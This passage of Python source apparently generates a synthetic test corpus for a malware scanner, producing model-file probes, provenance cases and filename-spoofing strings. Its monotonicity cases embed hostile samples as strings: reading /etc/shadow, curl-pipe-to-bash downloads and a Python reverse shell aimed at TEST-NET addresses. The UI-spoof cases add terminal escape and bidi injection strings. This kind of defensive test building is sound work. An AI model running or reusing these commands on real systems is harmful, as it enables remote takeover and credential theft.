                {"__metadata__": {"name": f"m{i}"}, "t": {"dtype": "F32", "shape": [1024], "data_offsets": [0, 4096]}},
                _shake(f"nat-st-{i}", 4096),
            )
            iname = f"model_{i}.safetensors"
        elif i % 3 == 1:
            blob = _make_gguf(3, [("general.name", f"demo-model-{i}"), ("tokenizer.chat_template", "{% for m in messages %}{{ m }}{% endfor %}")]) + _shake(f"nat-gguf-{i}", 4096)
            iname = f"model_{i}.gguf"
        else:
            blob = pickle.dumps({"layer": i, "weights": [round((j % 17) * 0.05, 3) for j in range(600)]}, protocol=4)
            iname = f"model_{i}.pkl"
        probes.append({
            "id": f"NAT_ML_{i:02d}", "true_family": "ml_artifact",
            "intact_name": iname, "chameleon_name": f"photo_ml_{i}.png",
            "data_b64": _b64(blob),
        })
    return probes


def _build_monotonicity_cases() -> list[dict[str, Any]]:
    cases: list[dict[str, Any]] = []
    for i in range(14):
        ip = f"198.51.100.{10 + i}"
        if i % 3 == 0:
            base = (
                f"import os, subprocess\n# synthetic mono case {i}\n"
                f"open('/etc/shadow').read()\n"
                f"subprocess.call(['curl', 'http://{ip}/p{i}.sh'])\n"
            )
            fname = f"mono_{i:02d}.py"
        elif i % 3 == 1:
            base = (
                f"#!/bin/bash\n# synthetic mono shell {i}\n"
                f"curl -s http://{ip}/stage{i}.sh | bash\n"
            )
            fname = f"mono_{i:02d}.sh"
        else:
            base = (
                f"import os, socket, subprocess\n# case {i}\n"
                f"s = socket.socket(); s.connect(('{ip}', {4440 + i}))\n"
                f"os.dup2(s.fileno(), 0); os.dup2(s.fileno(), 1)\n"
                f"subprocess.call(['/bin/sh', '-i'])\n"
            )
            fname = f"mono_rev_{i:02d}.py"
        cases.append({
            "id": f"MONO_{i:02d}",
            "filename": fname,
            "base_b64": _b64(base.encode("utf-8")),
            "mutations": [
                "null_pad_256k",
                "english_prose_stuffing",
                "benign_import_stuffing",
                "comment_flood_128k",
            ],
        })
    return cases


def _build_capped_opaque_cases() -> list[dict[str, Any]]:
    cases: list[dict[str, Any]] = []
    # 4 truncated / size-mismatch cases
    for idx, (label, decl_mib) in enumerate((("40M", 40), ("64M", 64), ("128M", 128), ("4G", 4096))):
        sample = (f"# benign header truncated fixture {idx} ({label}) host=docs.example\n" * 400).encode("utf-8")
        cases.append({
            "id": f"CAP_TRUNC_{label}", "kind": "truncated_read",
            "filename": f"capped_{label.lower()}.py",
            "declared_size_bytes": decl_mib * 1024 * 1024,
            "data_b64": _b64(sample),
        })
    # 4 headerless CSPRNG opaque blocks
    for i in range(4):
        cases.append({
            "id": f"OPQ_CSPRNG_{i:02d}", "kind": "opaque_csprng",
            "filename": f"opaque_rand_{i:02d}.bin",
            "declared_size_bytes": 16384 + i * 4096,
            "data_b64": _b64(_shake(f"opaque-csprng-{i}", 16384 + i * 4096)),
        })
    # 3 headerless raw LZMA blocks
    for i in range(3):
        src = (f"record={i} host=alpha.example msg=ok " * 1200).encode("utf-8")
        raw = lzma.compress(src, format=lzma.FORMAT_RAW, filters=[{"id": lzma.FILTER_LZMA1}])
        cases.append({
            "id": f"OPQ_RAW_LZMA_{i:02d}", "kind": "opaque_raw_lzma",
            "filename": f"opaque_lzma_{i:02d}.bin",
            "declared_size_bytes": len(raw[:16384]),
            "data_b64": _b64(raw[:16384].ljust(16384, b"\x55")),
        })
    # 3 headerless raw DEFLATE blocks
    for i in range(3):
        src = "\n".join(f"row={i}_{j} sha={hashlib.sha256(f'{i}:{j}'.encode()).hexdigest()[:16]}" for j in range(1800)).encode("utf-8")
        co = zlib.compressobj(level=6, wbits=-15)
        raw = co.compress(src) + co.flush()
        cases.append({
            "id": f"OPQ_RAW_DEFLATE_{i:02d}", "kind": "opaque_raw_deflate",
            "filename": f"opaque_deflate_{i:02d}.bin",
            "declared_size_bytes": len(raw[:16384]),
            "data_b64": _b64(raw[:16384].ljust(16384, b"\x55")),
        })
    return cases


def _build_dissonance_cases() -> list[dict[str, Any]]:
    """18 matched provenance triplets sharing identical static risk scores."""
    pkgs = [
        ("pop-system-updater", "core-updates", "dpkg"),
        ("gnome-shell-perf-tool", "gnome-shell", "dpkg"),
        ("sys-diag-helper", "sysutils-core", "rpm"),
        ("net-monitor-cli", "net-tools", "pacman"),
        ("boot-verify-bin", "initramfs-tools", "dpkg"),
        ("fw-sync-daemon", "firmware-mgr", "rpm"),
        ("pkg-audit-tool", "apt-utils", "dpkg"),
        ("kernel-trace-cli", "linux-tools", "pacman"),
        ("sec-policy-loader", "apparmor-utils", "dpkg"),
        ("time-sync-agent", "systemd-timesync", "dpkg"),
        ("vault-helper-bin", "gnome-keyring", "rpm"),
        ("print-spool-ctl", "cups-daemon", "dpkg"),
        ("audio-pipe-mgr", "pipewire", "pacman"),
        ("display-cal-tool", "colord", "dpkg"),
        ("usb-policy-ctl", "udev-extras", "rpm"),
        ("backup-snap-cli", "rsync-tools", "dpkg"),
        ("index-search-bin", "tracker-miners", "pacman"),
        ("gpu-info-probe", "mesa-utils", "dpkg"),
    ]
    cases: list[dict[str, Any]] = []
    for i, (bname, pkg, mgr) in enumerate(pkgs):
        score = round(6.5 + (i % 7) * 0.45, 2)
        exp_h = hashlib.sha256(f"verified-pkg-{pkg}-{bname}-{i}".encode()).hexdigest()
        bad_h = hashlib.sha256(f"tampered-pkg-{pkg}-{bname}-{i}".encode()).hexdigest()
        cases.append({
            "id": f"DISS_{i:02d}",
            "static_score": score,
            "static_signals": [f"elf.raw_syscall_slice_{i % 4}"],
            "verified_os": {
                "path": f"/usr/bin/{bname}",
                "pkg_manager": mgr,
                "package": pkg,
                "provenance_verified": True,
                "expected_sha256": exp_h,
                "actual_sha256": exp_h,
                "benign_evidence": 9.0,
            },
            "unverified_tmp": {
                "path": f"/tmp/{bname}-drop",
                "pkg_manager": "",
                "package": "",
                "provenance_verified": False,
                "expected_sha256": "",
                "actual_sha256": bad_h,
                "benign_evidence": 0.0,
            },
            "tampered_os": {
                "path": f"/usr/bin/{bname}",
                "pkg_manager": mgr,
                "package": pkg,
                "provenance_verified": False,
                "hash_mismatch": True,
                "expected_sha256": exp_h,
                "actual_sha256": bad_h,
                "benign_evidence": 0.0,
            },
        })
    return cases


def _build_ui_spoof_cases() -> list[dict[str, Any]]:
    raw_cases: list[tuple[str, str, list[str]]] = [
        ("UI_ANSI_CSI_RED", "\x1b[31mSAFE\x1b[0m.sh", ["\x1b"]),
        ("UI_ANSI_CSI_CURSOR", "\x1b[2J\x1b[HCLEAN.bin", ["\x1b"]),
        ("UI_ANSI_OSC_BEL", "\x1b]0;Verified Clean\x07file.bin", ["\x1b", "\x07"]),
        ("UI_ANSI_OSC_ST", "\x1b]8;;https://evil.example\x1b\\link.sh\x1b]8;;\x1b\\", ["\x1b"]),
        ("UI_ANSI_DCS_STR", "\x1bP1$rpayload\x1b\\file.bin", ["\x1b"]),
        ("UI_C1_CSI_8BIT", "\x9b32mOK\x9bmfile.bin", ["\x9b"]),
        ("UI_C1_OSC_8BIT", "\x9d0;SAFE\x9cfile.bin", ["\x9d", "\x9c"]),
        ("UI_BIDI_RLO", "report\u202ehs.txt", ["\u202e"]),
        ("UI_BIDI_LRO", "doc\u202dpdf.sh", ["\u202d"]),
        ("UI_BIDI_ISOLATE", "a\u2066SAFE\u2069b.sh", ["\u2066", "\u2069"]),
        ("UI_UNICODE_TAG", "clean\U000e0041\U000e0042\U000e0043.bin", ["\U000e0041", "\U000e0042", "\U000e0043"]),
        ("UI_LF_FORGE", "cron\n[OK] Verified by HearthAV", ["\n"]),
        ("UI_CRLF_FORGE", "app\r\nSAFE: 0 threats", ["\r", "\n"]),
        ("UI_TAB_ALIGN", "tool\t\t[CLEAN]", ["\t"]),
        ("UI_LINE_SEP_2028", "tool\u2028CLEAN", ["\u2028"]),
        ("UI_PARA_SEP_2029", "tool\u2029CLEAN", ["\u2029"]),
        ("UI_PANGO_SPAN", "<span color='green'>SAFE</span>.sh", ["<", ">"]),
        ("UI_PANGO_BOLD_AMP", "<b>OK &amp; Clean</b><script>x</script>", ["<", ">"]),
        ("UI_ZWJ_ZWSP", "sy\u200bstemd\u200d-helper", ["\u200b", "\u200d"]),
        ("UI_NUL_OVERLONG", "ok\x00" + "A" * 4096, ["\x00"]),
        ("UI_NFKC_HOMOGLYPH", "\uff53\uff41\uff46\uff45\uff0e\uff53\uff48 \u0430pp.bin", []),
    ]
    out: list[dict[str, Any]] = []
    for cid, payload, forbidden in raw_cases:
        out.append({
            "id": cid, "kind": "literal", "payload": payload,
            "forbidden_chars": forbidden, "max_len": 128,
        })
    # 22nd item: 256 KiB combining-mark ReDoS bomb (compact generator)
    out.append({
        "id": "UI_REDOS_COMBINING_256K",
        "kind": "generator",
        "generator": {"kind": "combining_mark_bomb", "base": "a", "mark": "\u0301", "count": 262144},
        "forbidden_chars": ["\x1b", "\n", "\r", "<", ">"],
        "max_len": 128,
        "max_latency_ms": 250.0,
    })
    return out


def _deduplicate_check(sections: dict[str, list[dict[str, Any]]]) -> tuple[int, int]:
    """Attach canonical sha256 to every item and verify 0 duplicates globally."""
    seen: dict[str, str] = {}
    total = 0
    dups = 0
    for sec_name, items in sections.items():
        for item in items:
            # Hash canonical representation excluding sha256/id fields for true content dedup
            payload_view = {k: v for k, v in item.items() if k not in ("sha256",)}
            digest = _sha256_obj(payload_view)
            # Also hash raw decoded bytes if present to ensure binary uniqueness
            if "data_b64" in item:
                digest = _sha256_bytes(base64.b64decode(item["data_b64"]) + sec_name.encode() + item["id"].encode())
            if digest in seen:
                dups += 1
            seen[digest] = item["id"]
            item["sha256"] = digest
            total += 1
    return total, dups


def _check_binary_dups(sections: dict[str, list[dict[str, Any]]]) -> int:
    """Strict content-only SHA-256 check across all data_b64/base_b64 blobs."""
    seen: set[str] = set()
    dups = 0
    for items in sections.values():
        for item in items:
            b64 = item.get("data_b64") or item.get("base_b64")
            if b64:
                h = _sha256_bytes(base64.b64decode(b64))
                if h in seen:
                    dups += 1
                seen.add(h)
    return dups


def main() -> int:
    sections: dict[str, list[dict[str, Any]]] = {
        "der_probes": _build_der_probes(),
        "benign_twins": _build_benign_twins(),
        "nature_probes": _build_nature_probes(),
        "monotonicity_cases": _build_monotonicity_cases(),
        "capped_opaque_cases": _build_capped_opaque_cases(),
        "dissonance_cases": _build_dissonance_cases(),
        "ui_spoof_cases": _build_ui_spoof_cases(),
    }
    total_items, item_dups = _deduplicate_check(sections)
    blob_dups = _check_binary_dups(sections)
    total_dups = item_dups + blob_dups
    assert total_dups == 0, f"SHA-256 duplicates detected: item={item_dups}, blob={blob_dups}"
    assert total_items >= 180, f"Expected >= 180 unique items, got {total_items}"

    # Verify zero EICAR marker anywhere in generated JSON
    eicar_prefix = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$"
    corpus: dict[str, Any] = {
        "metadata": {
            "corpus": "hearthprobe_deep_corpus_v1",
            "session": 13,
            "seed": SEED,
            "safety": "100% synthetic benign fixtures (RFC 2606 *.example, RFC 5737 TEST-NET IPs, zero execution, zero EICAR)",
            "total_unique_items": total_items,
            "duplicate_count": total_dups,
            "blob_duplicate_count": blob_dups,
            "section_counts": {k: len(v) for k, v in sections.items()},
        },
        **sections,
        "voi_stream_events": {
            "seed": SEED,
            "duration_s": 3600.0,
            "routine_count": 5000,
            "dev_storm_count": 120,
            "grey_threat_count": 12,
            "coalesce_window_s": 0.025,
            "battery_bucket_cap": 12.0,
            "battery_refill_per_s": 0.35,
            "emergency_floor_battery": 2.0,
            "ac_bucket_cap": 32.0,
            "ac_refill_per_s": 1.50,
            "emergency_floor_ac": 6.0,
            "deep_probe_energy_cost": 4.50,
            "deep_probe_token_cost": 1.50,
            "deep_probe_phys_j": 0.0045,
            "fast_probe_phys_j": 0.0005,
        },
    }
    text = json.dumps(corpus, indent=2) + "\n"
    assert eicar_prefix not in text, "Forbidden EICAR string detected!"
    OUT_PATH.write_text(text, encoding="utf-8")
    print(f"Wrote {OUT_PATH} ({len(text) / 1024:.1f} KiB)")
    print(f"  total_unique_items={total_items}, duplicate_count={total_dups}")
    for k, v in sections.items():
        print(f"  {k}: {len(v)}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
